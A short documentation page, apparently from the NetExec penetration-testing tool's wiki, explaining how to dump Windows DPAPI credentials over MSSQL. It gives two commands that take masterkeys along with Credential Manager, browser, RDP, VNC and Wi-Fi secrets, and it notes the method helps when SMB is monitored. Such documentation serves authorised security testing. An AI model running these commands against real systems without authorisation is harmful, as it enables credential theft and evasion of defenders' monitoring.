---
description: Dump DPAPI credentials using NetExec
---

# Dump DPAPI

You can dump DPAPI credentials over **MSSQL** with `--dpapi`. This loots masterkeys, Credential Manager, browsers, and scheduled-task creds — useful when SMB is monitored or blocked.

The same option is also available on WinRM and WMI. DPAPI-backed loot modules (`mobaxterm`, `mremoteng`, `rdcman`, `vnc`, `wam`, `wifi`) work on those protocols as well.

***

#### Usage

### Core DPAPI dump

```bash
nxc mssql <ip> -u user -p 'PASSWORD' --dpapi
```

### DPAPI-backed loot modules

```bash
nxc mssql <ip> -u user -p 'PASSWORD' -M mobaxterm -M mremoteng -M rdcman -M vnc -M wam -M wifi
```

#### References

{% embed url="https://x.com/al3x_n3ff/status/2099498723038416995" %}

{% embed url="https://x.com/al3x_n3ff/status/1993714525481341302" %}
